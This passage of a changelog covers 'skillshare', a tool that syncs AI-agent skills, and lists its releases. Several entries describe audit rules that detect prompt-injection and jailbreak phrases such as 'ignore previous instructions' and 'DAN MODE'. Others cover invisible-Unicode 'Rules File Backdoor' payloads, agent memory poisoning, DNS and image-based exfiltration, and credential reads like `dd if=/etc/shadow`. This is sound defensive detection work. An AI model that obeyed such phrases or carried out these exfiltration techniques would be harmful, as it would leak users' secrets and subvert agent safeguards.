- **SkipDir optimization** — directories matching `.skillignore` patterns are now skipped entirely during discovery (not entered), improving performance for large source trees

#### Full Gitignore Syntax for .skillignore

- **Gitignore-compatible pattern matching** — `.skillignore` now supports the full gitignore syntax instead of just exact names, prefixes, and trailing `*`. New supported features:

  | Pattern | Example | Behavior |
  |---------|---------|----------|
  | `**` | `**/test` | Match at any directory depth |
  | `?` | `?.md` | Match a single character |
  | `[abc]` | `[Tt]est` | Character class |
  | `!pattern` | `!important` | Negation — un-ignore a previously ignored skill |
  | `/pattern` | `/root-only` | Anchored to the .skillignore location |
  | `pattern/` | `build/` | Match directories only |
  | `\#`, `\!` | `\#file` | Escaped literal characters |

  ```bash
  # .skillignore — now supports gitignore syntax
  **/temp              # Ignore "temp" at any depth
  test-*               # Ignore all test- prefixed skills
  !test-important      # But keep test-important
  vendor/              # Ignore vendor directories only
  [Dd]raft*            # Character class matching
  ```
- **Parent directory inheritance** — if a directory is ignored, all its contents are automatically ignored too. `vendor` in `.skillignore` will exclude `vendor/lib/deep/skill` without needing `vendor/**`
- **Safe directory skipping with negation** — when negation patterns (`!`) are present, skillshare avoids skipping parent directories prematurely, ensuring negated skills inside ignored directories are still discovered

#### .skillignore Visibility

- **`status` shows .skillignore info** — when a `.skillignore` file exists, `status` now displays an extra line below the source path showing active pattern count and ignored skill count:
  ```
  Source: ~/.config/skillshare/skills (12 skills)
    .skillignore: 5 patterns, 3 skills ignored
  ```
- **`status --json` includes skillignore field** — the `source` object in JSON output now includes a `skillignore` field with `active`, `files`, `patterns`, `ignored_count`, and `ignored_skills`
- **`doctor --json` skillignore check** — a new `skillignore` check appears in the doctor output. Shows `pass` with pattern/ignored counts when `.skillignore` exists, or `info` status when absent
- **`info` status in doctor** — new fourth status alongside `pass`/`warning`/`error` for informational checks that are neither passing nor failing. Does not count toward errors or warnings

#### Web UI — .skillignore Editor

- **Config page tabs** — the Config page now has two tabs: `config.yaml` and `.skillignore`, switchable via the same pill toggle used on the Skills and Doctor pages. Each tab has independent save state
- **`.skillignore` editor** — full CodeMirror text editor for `.skillignore` with live stats showing how many skills are currently ignored. Below the editor, an "Ignored Skills" summary shows which skills are excluded
- **`GET/PUT /api/skillignore`** — new API endpoints for reading and writing the `.skillignore` file with ignore statistics

#### Web UI — Doctor Page Unification

- **SegmentedControl filter** — the Doctor page filter toggles (All/Error/Warning/Pass) now use the same `SegmentedControl` component as the Skills page, replacing the previous hand-styled buttons for visual consistency

#### Sync — .skillignore Ignored Skills

- **`sync` shows ignored skills** — after sync completes, the CLI now lists skills excluded by `.skillignore` with a source hint showing whether ignores come from the root-level file, repo-level files, or both:
  ```
  7 skill(s) ignored by .skillignore:
    • _team/vendor/lib
    • _team/feature-radar
    • draft-wip
    (from root .skillignore + 1 repo-level file)
  ```
- **`sync --json` includes `ignored_count` and `ignored_skills`** — JSON output now includes the full list of ignored skills for automation and scripting
- **`doctor` shows skillignore status** — the Checking Environment section now displays `.skillignore` pattern count and ignored skill count (was previously JSON-only)
- **Web UI Sync page** — a collapsible "Ignored by .skillignore" card appears on the Sync page showing which skills were excluded and whether the ignores come from root or repo-level files. An "ignored" badge also appears in the pending changes summary

#### Doctor Output Readability

- **Visual spacing in `doctor` output** — config directory paths, source/environment checks, and skill validation checks are now separated by blank lines for easier scanning
- **Duplicate skill names truncated** — when targets have overlapping skills isolated by filters, `sync` now shows only the first 5 names instead of dumping all (e.g., 14000+) on a single line

### Bug Fixes

- **`.skillignore` respected in all discovery paths** — `.skillignore` patterns were not applied during source discovery, causing `doctor` to report false "unverifiable (no metadata)" warnings for intentionally excluded directories (e.g., `.venv/` inside tracked repos). Discovery now consistently honors `.skillignore` across all commands ([#83](https://github.com/runkids/skillshare/issues/83))
- **`.skillignore` directory-only patterns during install** — patterns with trailing slash (e.g., `demo/`) now correctly match directories during `skillshare install` discovery, not just during sync
- **Quieter integrity checks** — `doctor` no longer warns about locally-created skills missing metadata (this is expected). Only installed skills with incomplete metadata are flagged, with skill names listed for easy identification
- **Doctor check labels** — the web UI Health Check page shows human-readable labels ("Source Directory", "Sync Status") instead of raw identifiers (`source`, `sync_drift`)
- **Doctor global mode in web UI** — `skillshare ui -g` now correctly passes `-g` to the doctor subprocess, preventing it from auto-detecting project mode when the server's working directory contains `.skillshare/config.yaml`

## [0.17.3] - 2026-03-16

### New Features

#### Centralized Skills Repo

- **`--config local` for project init** — `skillshare init -p --config local` gitignores `config.yaml` so each developer manages their own targets independently. Skills are shared via git, config stays local:
  ```bash
  # Creator: set up shared skills repo
  skillshare init -p --config local --targets claude
  skillshare install <skill> -p && git push

  # Teammate: clone and configure own targets
  git clone <repo> && cd <repo>
  skillshare init -p
  skillshare target add myproject ~/DEV/myproject/.claude/skills -p
  ```
- **Smart shared repo detection** — when a teammate clones a shared skills repo and runs `skillshare init -p`, skillshare auto-detects the shared repo pattern (config.yaml in .gitignore) and creates an empty config with guided next steps. No `--config local` flag needed for cloners

#### Init Source Path Prompt

- **Interactive source path customization** — `skillshare init` now asks whether you want to customize the source directory path instead of silently using the default (`~/.config/skillshare/skills/`). Use `--source` to skip the prompt in scripts:
  ```bash
  skillshare init                          # Prompts for source path
  skillshare init --source ~/my-skills     # Skips prompt
  ```

#### Target List Interactive TUI

- **Interactive target browser** — `skillshare target list` now launches a full-screen TUI with a split panel layout (target list on the left, detail panel on the right). Includes fuzzy filtering via `/` and keyboard navigation:
  ```bash
  skillshare target list           # Interactive TUI (default on TTY)
  skillshare target list --no-tui  # Plain text output
  ```
- **Mode picker** — press `M` on any target to change its sync mode (merge, copy, symlink) without leaving the TUI. Changes are saved to config immediately
- **Include/Exclude editor** — press `I` or `E` to open an inline pattern editor for the selected target. Add patterns with `a`, delete with `d` — changes persist to config on each action

#### Web UI — Filter Studio

- **Filter Studio page** — new dedicated page for managing target include/exclude filters at `/targets/{name}/filters`. Two-column layout: edit glob patterns on the left, see a live preview of which skills will sync on the right. Click any skill in the preview to toggle it between include/exclude:
  ```
  Dashboard → Targets → Customize filters → (Filter Studio opens)
  ```
- **Always-visible filter summary** — every target card on the Targets page now permanently displays a skill count line (`All 18 skills` or `12/18 skills`) with filter tag previews (max 3 tags, `+N more` for overflow). Replaces the hidden ghost "Filters" button that nobody noticed
- **Skill Detail — Target Distribution** — the skill detail sidebar now shows a "Target Distribution" card listing which targets this skill syncs to, with status indicators (synced, excluded, not included, SKILL.md targets mismatch). Links to Filter Studio for editing
- **Live preview with search** — Filter Studio's preview panel includes a search box to quickly find skills in the list, and updates in real-time (500ms debounce) as you add or remove patterns
- **`GET /api/sync-matrix`** — new API endpoint returning the authoritative skill × target sync matrix with status and reason for each entry. Supports `?target=` filter. `POST /api/sync-matrix/preview` accepts draft patterns for what-if preview without saving
- **Auto-commit on blur** — `FilterTagInput` now automatically adds the typed pattern when the input loses focus, preventing the common mistake of typing a pattern but forgetting to press Enter

#### Web UI — Skill Detail Styling

- **Post-it sidebar cards** — Metadata, Files, Security, Target Distribution, and Target Sync cards in the skill detail sidebar now use semantic pastel backgrounds in playful theme (yellow, green, blue, cyan) with thumbtack pin decorations. Clean theme uses white backgrounds
- **Hand-drawn manifest block** — the SKILL.md manifest area uses a sketchy dashed border with tape decoration in playful theme
- **Unified input borders** — all text inputs, textareas, selects, and tag inputs now use consistent `border-2 border-muted` styling with `focus:border-pencil` across the dashboard

### Bug Fixes

- **Web UI network error guidance** — the web dashboard now shows a clear "restart `skillshare ui`" message when the API server is unreachable, instead of a generic "Failed to fetch" error
- **`init --help` completeness** — `skillshare init --help` now shows the `--subdir` flag and lists flags in the same order as the documentation
- **Project trash gitignore** — `skillshare init -p` now automatically adds `trash/` to `.skillshare/.gitignore`, preventing soft-deleted skills from being accidentally committed. Existing projects are patched on the next `uninstall` run
- **Web UI target filter persistence** — target include/exclude filters set via the web dashboard are now correctly persisted; previously, in-memory state could drift from disk after saving, causing subsequent page loads to show stale filter values
- **Web UI extras list empty state** — the extras list page now renders correctly when no extras are configured, fixing a missing tour target in the empty state
- **Partial init repair auto-select** — `skillshare init -p` now automatically selects all detected targets when repairing a partial initialization (`.skillshare/` exists but `config.yaml` is missing), instead of prompting you to pick from a checklist
- **Target list TUI help bar** — scroll hints (`Ctrl+d/u`) and help bar key ordering now follow the same convention as other TUIs (navigate → filter → scroll → actions → quit)
- **Web UI server stability** — fixed a potential crash when concurrent API requests (e.g., multiple browser tabs) hit the dashboard while target config was being modified

## [0.17.2] - 2026-03-14

### New Features

#### Web UI Git Sync Enhancements

- **Repository Info Card** — the Git Sync page now displays a card showing the current repository URL, branch, and latest commit at the top of the page
- **Branch switcher** — switch between git branches directly from the Git Sync page without leaving the web dashboard

#### Web UI Backup & Sidebar

- **Backup page restore UX** — improved restore flow with clearer action buttons and confirmation dialogs
- **Collapsible sidebar tools** — sidebar tool sections can now be collapsed/expanded to reduce visual clutter

#### CLI TUI Improvements

- **Trash TUI split panel** — the trash list now uses the same left-right split panel layout as other TUIs, with a detail panel showing item info alongside the list

### Bug Fixes

- **Backup command spinner** — `skillshare backup` now shows a progress spinner during backup operations instead of appearing frozen
- **Git Sync footer layout** — Push/Pull action buttons are now pinned to the bottom of the page and no longer shift when content changes

### Performance

- **Restore TUI async size calculation** — backup version sizes are now computed asynchronously in the background instead of blocking the TUI. Large backups with many versions no longer freeze the interface when browsing or selecting versions. Detail panel I/O is capped at 20 skills to prevent lag on large backups

## [0.17.1] - 2026-03-13

### New Features

#### Web UI Theme System

- **Multi-theme support** — the web dashboard now offers two visual styles and three color modes, switchable via the **Theme** button in the sidebar:
  - **Styles**: `Clean` (professional, minimal) and `Playful` (hand-drawn borders, organic shapes)
  - **Modes**: `Light`, `Dark`, and `System` (follows OS preference)
  - Preferences persist in localStorage across sessions. Default: Playful + Light

#### Init Source Subdirectory

- **Subdirectory prompt during init** — `skillshare init` now prompts whether to store skills in a subdirectory instead of the repository root. Useful when embedding skills inside a dotfiles or monorepo:
  ```bash
  skillshare init --remote git@github.com:you/dotfiles.git --subdir skills
  ```
  This sets the source path to `~/.config/skillshare/skills/skills/`, keeping the repo root free for README, CI config, and other non-skill files

### Bug Fixes

- **Collect skips `.git/` directories** — `skillshare collect` now excludes `.git/` when copying skills from target to source. Previously, collecting a git-cloned repo (e.g., `obra/superpowers` in `~/.cursor/skills/`) could produce only empty directories because `filepath.Walk` would abort on `.git/` pack files
- **Actionable git error messages** — `skillshare install` and `skillshare update` now show context-specific guidance instead of raw exit codes when git operations fail:
  - Authentication failures suggest token env vars (`GITHUB_TOKEN`, `GITLAB_TOKEN`, etc.), SSH URLs, or `gh auth login`
  - SSL certificate errors suggest custom CA bundle, SSH, or `GIT_SSL_NO_VERIFY`
  - Token rejections distinguish between missing auth and expired/invalid tokens
  - Divergent branch conflicts show the `fatal:` line instead of just `exit status 128`

## [0.17.0] - 2026-03-11

### Breaking Changes

- **Extras directory structure** — extras source files are now stored under `extras/<name>/` instead of directly under the config root. Existing directories are **auto-migrated** on first `sync extras` run. No manual action required

### New Features

#### First-Class Extras Command Group

Extras (non-skill resources like rules, prompts, commands) are now a first-class feature with their own command group:

- **`extras init`** — create a new extra with interactive TUI wizard or CLI flags:
  ```bash
  skillshare extras init rules --target ~/.claude/rules --target ~/.cursor/rules
  skillshare extras init prompts --target .claude/prompts --mode copy -p
  ```
- **`extras list`** — view all configured extras with sync status (`synced`, `drift`, `not synced`, `no source`). Interactive TUI with split-pane detail view, or `--json` / `--no-tui` output
- **`extras mode`** — change sync mode of an extra's target from CLI, TUI (`M` key), or Web UI:
  ```bash
  skillshare extras rules --mode copy                   # single target auto-resolved
  skillshare extras mode rules --target ~/.claude/rules --mode copy
  ```
- **`extras remove`** — remove an extra from config (source files and synced targets are preserved)
- **`extras collect`** — reverse-sync local files from a target back into the extras source directory:
  ```bash
  skillshare extras collect rules --from ~/.claude/rules --dry-run
  ```
- **Project mode** — all extras commands support `--project`/`-p` for `.skillshare/` scoped extras

#### Extras Integration with Existing Commands

- **`status`** — shows extras file count and target count per extra
- **`doctor`** — checks that extras source directories exist and target parent directories are reachable
- **`diff`** — automatically includes per-file diff for extras targets when configured
- **`sync extras --json`** — structured JSON output for programmatic consumption
- **`sync --all -p`** — project-mode `--all` now includes extras sync

#### Web UI Redesign

The web dashboard (`skillshare ui`) received a complete visual overhaul — replacing the hand-drawn aesthetic with a clean, minimal design:

- **Redesigned design system** — new DM Sans typography, clean border-radius, streamlined color palette with proper dark mode support
- **Table view with pagination** — skills and search results now offer a table view alongside the existing card/grouped views, with client-side pagination for large collections
- **Sticky search and filters** — SkillsPage toolbar stays pinned at the top while scrolling, with grouped view sticky headers
- **Keyboard modifier shortcuts** — press `?` to see available shortcuts, with an on-screen HUD overlay showing active modifiers
- **Sync progress animation** — visual feedback during sync operations
- **Onboarding tour** — step-by-step spotlight tour for first-time users, highlighting key features
- **Shared UI components** — new DialogShell, IconButton, Pagination, and SegmentedControl components for consistent interactions across pages

#### Web UI Extras Page

- New **Extras page** in the web dashboard with list, sync, remove, add-extra modal, and inline mode dropdown per target
- **Dashboard card** showing extras count, total files, and total targets
- REST API: `GET /api/extras`, `GET /api/extras/diff`, `POST /api/extras`, `POST /api/extras/sync`, `PATCH /api/extras/{name}/mode`, `DELETE /api/extras/{name}`

#### Custom GitLab Domain Support

- **JihuLab auto-detection** — hosts containing `jihulab` in the name (e.g., `jihulab.com`) are now automatically detected alongside `gitlab`, so nested subgroup URLs work without any config
- **`gitlab_hosts` config** — declare self-managed GitLab hostnames so skillshare treats URLs with nested subgroup paths correctly. Hosts containing `gitlab` or `jihulab` in the name are detected automatically; this config is for other custom domains like `git.company.com`:
  ```yaml
  # ~/.config/skillshare/config.yaml (or .skillshare/config.yaml)
  gitlab_hosts:
    - git.company.com
    - code.internal.io
  ```
  ```bash
  # With config above, full path is treated as repo (not owner/repo + subdir)
  skillshare install git.company.com/team/frontend/ui
  ```
  Without config, append `.git` as a workaround: `git.company.com/team/frontend/ui.git`

- **`SKILLSHARE_GITLAB_HOSTS` env var** — comma-separated list of GitLab hostnames for CI/CD pipelines that don't have a config file:
  ```bash
  SKILLSHARE_GITLAB_HOSTS=git.company.com,code.internal.io skillshare install git.company.com/team/frontend/ui
  ```
  When both the env var and config file are set, their values are merged (deduplicated). Invalid entries in the env var are silently skipped

### Bug Fixes

- **GitLab subgroup URL parsing** — `skillshare install` now correctly handles GitLab nested subgroup URLs with arbitrary depth. Previously, URLs like `gitlab.com/group/subgroup/project` were misinterpreted as repo `group/subgroup` with subdir `project`. Now the entire path is treated as the repo path:
  ```bash
  # These all work now (previously failed)
  skillshare install gitlab.com/group/subgroup/project
  skillshare install onprem.gitlab.internal/org/sub1/sub2/project
  skillshare install https://gitlab.com/group/subgroup/project.git
  ```
  To specify a subdir within a multi-segment repo, use `.git` as the explicit boundary:
  ```bash
  # Clone group/subgroup/project, install from skills/my-skill subdir
  skillshare install gitlab.com/group/subgroup/project.git/skills/my-skill
  ```
  Non-GitLab hosts (GHE, Gitea, etc.) retain the original `owner/repo` + subdir behavior. GitLab web URLs with `/-/tree/` and Bitbucket `/src/` markers continue to work as before. `--track` mode generates correct names for subgroup paths (e.g., `group-subgroup-project`)
- **HTTPS fallback on non-GitLab hosts** — fixed platform-aware HTTPS URL parsing that could misroute GitHub Enterprise and Gitea URLs with subdirectory paths
- **Skill discovery in projects** — `skillshare install` now skips known AI tool config directories (`.claude/`, `.cursor/`, etc.) when scanning a project directory for skills, preventing circular discovery and false duplicates
- **Sync collision message** — `skillshare sync` now shows both duplicate skill names in collision warning messages for easier troubleshooting
- **Extras mode switch without `--force`** — changing an extra's sync mode (e.g., from `merge` to `copy`) and re-syncing now automatically replaces old symlinks. Previously, leftover symlinks from the old mode were treated as conflicts requiring `--force`

## [0.16.14] - 2026-03-09

### New Features

#### Terminal Rendering Improvements

- **SGR dim for consistent gray text** — all dim/gray text across CLI and TUI now uses the SGR dim attribute (`\x1b[0;2m`) instead of bright-black (`\033[90m`) or fixed 256-color grays. This adapts to any terminal theme — dark, light, or custom — instead of rendering too dark or invisible on certain configurations
- **Progress bar counter visibility** — the file counter (e.g. `0/63947`) now appears at a fixed position right after the percentage, preventing it from being pushed off-screen by long titles on narrow terminals:
  ```
  ■■■■■■■■■■■■･････ 69%  0/63947  Updating files
  ```
- **Progress bar accent color** — progress bar now uses cyan (the project accent color) instead of orange, matching spinners, titles, and other interactive elements

### Bug Fixes

- Fixed progress bar getting stuck at 99% on large scans (e.g. 63k+ skills) — parallel scan workers could race past the final frame, leaving the bar one tick short of 100%
- Fixed skill path segments (e.g. `security/` in `security/sarif-parsing`) rendering as fixed 256-color gray in TUI list and audit views — now uses theme-adaptive dim

## [0.16.13] - 2026-03-06

### New Features

#### TUI Grouped Layout

- **Grouped skill list** — `skillshare list` TUI now groups skills by tracked repo with visual separators. Each group shows the repo name and skill count. Standalone (local) skills appear in their own section. When only one group exists, separators are omitted for a cleaner view
  ```
  ── runkids-my-skills (42) ──────────────
    ✓ security/skill-improver
    ! security/audit-demo-debug-exfil
  ── standalone (27) ─────────────────────
    ! react-best-practices
  ```
- **Grouped audit results** — `skillshare audit` TUI uses the same grouped layout. Panel height dynamically adjusts based on footer content, maximizing visible rows
- **Structured filter tags** — filter skills precisely with `key:value` tags in the `/` filter input:
  ```
  t:tracked g:security audit
  → type=tracked AND group contains "security" AND free text "audit"
  ```
  Available tags: `t:`/`type:` (tracked/remote/local/github), `g:`/`group:` (substring), `r:`/`repo:` (substring). Multiple tags use AND logic. Tracked skills now show a repo-name badge so they remain identifiable even in filtered results without group headers

#### New Targets

- **3 new AI agent targets** — Warp, Purecode AI (`purecode`), and Witsy, bringing supported tools to 55+

### Bug Fixes

- Fixed long skill names wrapping to multiple lines in list and audit TUIs — names now truncate with `…` when exceeding column width
- Fixed items at the bottom of the audit TUI list being hidden behind the footer
- Fixed detail panel showing duplicate information (installed date, repo name repeated across sections)
- Reduced color noise in audit CLI and TUI output — non-zero counts use semantic severity colors, zero counts are dimmed
- Fixed devcontainer wrapper not suppressing redirect banner for `-j` short flag

## [0.16.12] - 2026-03-06

### New Features

#### Structured JSON Output

- **`--json` flag on 8 more commands** — structured JSON output for agent and CI/CD consumption, bringing total coverage to 12 commands:
  - Mutating: `sync`, `install`, `update`, `uninstall`, `collect`
  - Read-only: `target list`, `status`, `diff`
  ```bash
  skillshare status --json                          # overview as JSON
  skillshare list --json | jq '.[].name'            # extract skill names
  skillshare sync --json | jq '.details'            # per-target sync details
  skillshare install github.com/user/repo --json    # non-interactive install
  ```
  - For mutating commands, `--json` implies `--force` (skips interactive prompts)
  - Fully silent: no spinners, no stderr progress — only pure JSON on stdout
  - Previously supported: `audit --format json`, `log --json`, `check --json`, `list --json`
- **`status --project --json`** — project-mode status now supports `--json` output

### Bug Fixes

- Fixed `--json` mode leaking spinner and progress text to stderr, breaking `2>&1 | jq .` pipelines
- Fixed non-zero exit codes being swallowed in `--json` error paths
- Fixed `status --json` showing hardcoded analyzer list instead of actual active analyzers
- Fixed argument validation being skipped in `status --project` mode

### Performance

- **Parallelized git dirty checks** — `status --json` now runs git status checks concurrently across tracked repos

## [0.16.11] - 2026-03-05

### New Features

#### Supply-Chain Trust Verification

- **Metadata analyzer** — new audit analyzer that cross-references SKILL.md metadata against the actual git source URL to detect social-engineering attacks:
  - `publisher-mismatch` (HIGH): skill claims an organization (e.g., "by Anthropic") but repo owner differs
  - `authority-language` (MEDIUM): skill uses authority words ("official", "verified") from an unrecognized source
  ```bash
  skillshare audit                         # metadata analyzer runs by default
  skillshare audit --analyzer metadata     # run metadata analyzer only
  ```

#### Hardcoded Secret Detection

- **10 new audit rules** (`hardcoded-secret-0` through `hardcoded-secret-9`) detect inline API keys, tokens, and passwords embedded in skill files:
  - Google API keys, AWS access keys, GitHub PATs (classic + fine-grained), Slack tokens, OpenAI keys, Anthropic keys, Stripe keys, PEM private key blocks, and generic `api_key`/`password` assignments
  - Severity: HIGH — blocks installation at default threshold
  ```bash
  skillshare audit                         # hardcoded secrets detected automatically
  skillshare audit rules --pattern hardcoded-secret  # list all secret rules
  ```

#### Skill Integrity Verification

- **`doctor` integrity check** — verifies installed skills haven't been tampered with by comparing current file hashes against stored `.skillshare-meta.json` hashes:
  ```
  ✓ Skill integrity: 5/6 verified
  ⚠ _team-repo__api-helper: 1 modified
  ⚠ Skill integrity: 1 skill(s) unverifiable (no metadata)
  ```

#### Web UI Streaming & Virtualization

- **Real-time SSE streaming** — all long-running web dashboard operations (audit, update, check, diff) now stream results via Server-Sent Events with per-item progress bars instead of waiting for the full batch
- **Per-skill audit** — audit individual skills directly from the skill detail page
- **Virtualized scrolling** — audit results and diff item lists now use virtual scrolling for smooth performance with large datasets (replaces "Show more" pagination)

### Improvements

- **SSL error guidance** — `skillshare install` now detects SSL certificate errors and shows actionable options (custom CA bundle, SSH, or skip verification)
- **Cleaner TUI layout** — removed detail panel box borders in list/log views for a cleaner, less cluttered appearance

## [0.16.10] - 2026-03-04

### New Features

#### Sync Extras

- **`sync extras` subcommand** — sync non-skill resources (rules, commands, memory files, etc.) from your config directory to arbitrary target paths:
  ```bash
  skillshare sync extras              # sync all configured extras
  skillshare sync extras --dry-run    # preview without changes
  skillshare sync extras --force      # overwrite existing files
  ```
  Each extra supports per-target sync modes (`symlink`, `copy`, or `merge`). Configure in `config.yaml`:
  ```yaml
  extras:
    - name: rules
      targets:
        - path: ~/.claude/rules
        - path: ~/.cursor/rules
          mode: copy
  ```
- **`sync --all` flag** — run skill sync and extras sync together in one command:
  ```bash
  skillshare sync --all
  ```

#### TUI Preferences

- **`tui` subcommand** — persistently enable or disable interactive TUI mode:
  ```bash
  skillshare tui          # show current setting
  skillshare tui off      # disable TUI globally
  skillshare tui on       # re-enable TUI
  ```
  When disabled, all commands fall back to plain text output. Setting is stored in `config.yaml`.

### Bug Fixes

- Fixed TUI detail panel bottom content being clipped in list view

### Documentation

- Added sync extras documentation to website, built-in skill, and README
- Split monolith audit page into focused sub-pages for easier navigation

## [0.16.9] - 2026-03-03

### New Features

#### Audit Rules Management

- **`audit rules` subcommand** — browse, search, disable, enable, and override severity for individual rules or entire patterns:
  ```bash
  skillshare audit rules                          # interactive TUI browser
  skillshare audit rules --format json             # machine-readable listing
  skillshare audit rules disable credential-access-ssh-private-key
  skillshare audit rules disable --pattern prompt-injection
  skillshare audit rules severity my-rule HIGH
  skillshare audit rules reset                     # restore built-in defaults
  skillshare audit rules init                      # create starter audit-rules.yaml
  ```
- **Audit Rules TUI** — two-level interactive browser with accordion pattern groups, severity tabs (ALL/CRIT/HIGH/MED/LOW/INFO/OFF), text filter, and inline disable/enable/severity-override actions
- **Pattern-level rule overrides** — `audit-rules.yaml` now supports pattern-level entries (e.g., `prompt-injection: disabled: true`) that apply to all rules under a pattern

#### Security Policy & Deduplication

- **`--profile` flag** — preset security profiles that set block threshold and deduplication mode in one flag:
  ```bash
  skillshare audit --profile strict      # blocks on HIGH+, global dedupe
  skillshare audit --profile permissive  # blocks on CRITICAL only, legacy dedupe
  ```
  Profiles: `default` (CRITICAL threshold, global dedupe), `strict` (HIGH threshold, global dedupe), `permissive` (CRITICAL threshold, legacy dedupe)
- **`--dedupe` flag** — control finding deduplication: `global` (default) deduplicates across all skills using SHA-256 fingerprints; `legacy` keeps per-skill behavior
- **Policy display** — active policy (profile, threshold, dedupe mode) shown in audit header, summary box, and TUI footer

#### Analyzer Pipeline

- **`--analyzer` flag** — run only specific analyzers (repeatable): `static`, `dataflow`, `tier`, `integrity`, `structure`, `cross-skill`:
  ```bash
  skillshare audit --analyzer static --analyzer dataflow
  ```
- **Finding enrichment** — JSON, SARIF, and Markdown outputs now include `ruleId`, `analyzer`, `category`, `confidence`, and `fingerprint` fields per finding
- **Category-based threat breakdown** — summary now shows threat counts by category (injection, exfiltration, credential, obfuscation, privilege, integrity, structure, risk) across all output channels (CLI, TUI, JSON, Markdown)
- **Semantic coloring** — TUI summary footer and CLI summary box use per-category colors for the Threats breakdown line

#### New Detection Rules

- **Interpreter tier (T6)** — audit classifies Turing-complete runtimes (`python`, `node`, `ruby`, `perl`, `lua`, `php`, `bun`, `deno`, `npx`, `tsx`, `pwsh`, `powershell`) as T6:interpreter. Versioned binaries like `python3.11` are also recognized. Tier combination findings: `tier-interpreter` (INFO) and `tier-interpreter-network` (MEDIUM when combined with network commands)
- **Expanded prompt injection detection** — new rules detect `OVERRIDE:`/`IGNORE:`/`ADMIN:`/`ROOT:` prefixes, agent directive tags (`<system>`, `</instructions>`), and jailbreak directives (`DEVELOPER MODE`, `DEV MODE`, `DAN MODE`, `JAILBREAK`)
- **Table-driven credential access detection** — credential rules are now generated from a data table covering 30+ sensitive paths (SSH keys, AWS/Azure/GCloud credentials, GnuPG keyrings, Kubernetes config, Vault tokens, Terraform credentials, Docker config, GitHub CLI tokens, macOS Keychains, shell history, and more) across 5 access methods (read, copy, redirect, dd, exfil). Supports `~`, `$HOME`, `${HOME}` path variants. Includes an INFO-level heuristic catch-all for unknown home dotdirs. Rule IDs are now descriptive (e.g., `credential-access-ssh-private-key` instead of `credential-access-0`)
- **Cross-skill credential × interpreter** — new cross-skill rule `cross-skill-cred-interpreter` (MEDIUM) flags when one skill reads credentials and another has interpreter access
- **Markdown image exfiltration detection** — new rule detects external markdown images with query parameters (`![img](https://...?data=...)`) as a potential data exfiltration vector
- **Invisible payload detection** — detects Unicode tag characters (U+E0001–U+E007F) that render at 0px width but are fully processed by LLMs. Primary vector for "Rules File Backdoor" attacks. Uses dedicated `invisible-payload` pattern to ensure CRITICAL findings are never suppressed in tutorial contexts
- **Output suppression detection** — detects directives that hide actions from the user ("don't tell the user", "hide this from the user", "remove from conversation history"). Strong indicator of supply-chain attacks
- **Bidirectional text detection** — detects Unicode bidi control characters (U+202A–U+202E, U+2066–U+2069) used in Trojan Source attacks (CVE-2021-42574) that reorder visible text
- **Config/memory file poisoning** — detects instructions to modify AI agent configuration files (`MEMORY.md`, `CLAUDE.md`, `.cursorrules`, `.windsurfrules`, `.clinerules`)
- **DNS exfiltration detection** — detects `dig`/`nslookup`/`host` commands with command substitution (`$(...)` or backticks) that encode stolen data in DNS subdomain queries
- **Self-propagation detection** — detects instructions that tell AI to inject/insert payloads into all/every/other files, a repository worm pattern
- **Markdown comment injection** — detects prompt injection keywords hidden inside markdown reference-link comments (`[//]: # (ignore previous instructions...)`)
- **Untrusted package execution** — detects `npx -y`/`npx --yes` (auto-execute without confirmation) and `pip install https://` (install from URL, not PyPI registry)
- **Additional invisible Unicode** — detects soft hyphens (U+00AD), directional marks (U+200E–U+200F), and invisible math operators (U+2061–U+2064) at MEDIUM severity
- **`env` prefix handling** — command tier classifier now correctly classifies `env python3 script.py` as T6:interpreter instead of T0:read-only

### Performance

- **Regex prefilters** — static analyzer now applies conservative literal-substring prefilters before running regex, reducing scan time on large skills

### Bug Fixes

- **Regex bypass vulnerabilities closed** — fixed prompt injection rules that could be bypassed with leading whitespace or mixed case; fixed data-exfiltration image rule whose exclude pattern allowed `.png?stolen_data` to pass; fixed `dd if=/etc/shadow` being mislabeled as `destructive-commands` instead of `credential-access`
- **SSH public key false positive** — `~/.ssh/id_rsa.pub` and other `.pub` files no longer trigger CRITICAL credential-access findings (only private keys are flagged)
- **Catch-all regex bypass** — fixed heuristic catch-all rule that could be silenced when a known credential path appeared on the same line as an unknown dotdir
- **Structured output ANSI leak** — `audit --format json/sarif/markdown` no longer leaks pterm cursor hide/show ANSI codes into stdout
- **Severity-only merge no longer wipes rules** — editing only severity in `audit-rules.yaml` no longer drops the rule's regex patterns
- **Profile threshold fallback** — profile presets now correctly set block threshold when config has no explicit `block_threshold`
- **TreeSpinner ghost cursor** — fixed missing `WithWriter` that caused cursor hide/show codes to leak on structured output
- **TUI summary overflow** — category threat breakdown now renders on a separate line to prevent horizontal overflow on narrow terminals

## [0.16.8] - 2026-03-02

### New Features

- **`audit --format`** — new `--format` flag supports `text` (default), `json`, `sarif`, and `markdown` output formats. `--json` is now deprecated:
  ```bash
  skillshare audit --format sarif     # SARIF 2.1.0 for GitHub Code Scanning
  skillshare audit --format markdown  # Markdown report for GitHub Issues/PRs
  skillshare audit --format json      # Machine-readable JSON
  ```
- **Analyzability score** — each audited skill now receives an analyzability percentage (how much of the skill's content can be statically analyzed). Shown per-skill in audit output and as an average in the summary
- **Command safety tiering (T0–T5)** — audit classifies shell commands by behavioral tier: T0 read-only, T1 mutating, T2 destructive, T3 network, T4 privilege, T5 stealth. Tier labels appear alongside pattern-based findings for richer context
- **Dataflow taint tracking** — audit detects cross-line exfiltration patterns: credential reads or environment variable access on one line followed by network sends (`curl`, `wget`, etc.) on a subsequent line
- **Cross-skill interaction detection** — when auditing multiple skills, audit now checks for dangerous capability combinations across skills (e.g., one skill reads credentials while another has network access). Results are also exposed in the REST API (`GET /api/audit`)
- **Audit TUI filter** — the `/` filter in the audit TUI now searches across risk level, status (blocked/warning/clean), max severity, finding pattern names, and file names — not just skill names
- **Pre-commit hook** — `.pre-commit-hooks.yaml` for the [pre-commit](https://pre-commit.com/) framework. Runs `skillshare audit -p` on every commit to catch security issues before they land:
  ```yaml
  repos:
    - repo: https://github.com/runkids/skillshare
      rev: v0.16.8
      hooks:
        - id: skillshare-audit
  ```
- **AstrBot target** — new target for AstrBot AI assistant (`~/.astrbot/data/skills`)
- **Cline target updated** — Cline now uses the universal `.agents/skills` project path

### Performance

- **Cross-skill analysis O(N) rewrite** — cross-skill interaction detection rewritten from O(N²) pair-wise comparison to O(N) capability-bucket approach, significantly faster for large skill collections

### Bug Fixes

- **TUI gray text contrast** — improved gray text readability on dark terminals by increasing ANSI color contrast
